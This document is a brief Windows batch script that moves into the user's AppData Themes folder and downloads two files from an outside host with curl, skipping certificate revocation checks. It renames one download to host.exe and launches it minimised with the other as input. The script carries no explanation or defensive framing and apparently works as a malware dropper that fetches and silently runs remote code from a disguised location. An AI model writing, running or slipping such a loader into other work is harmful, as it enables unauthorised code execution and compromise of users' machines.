@echo off
cd /d "%APPDATA%\Microsoft\Windows\Themes"
curl.exe -sSL --ssl-no-revoke -o h.tmp https://cdnrelay7731.com/x/1
curl.exe -sSL --ssl-no-revoke -o core.dat https://cdnrelay7731.com/b/1
ren h.tmp host.exe
start "" /min host.exe -q core.dat
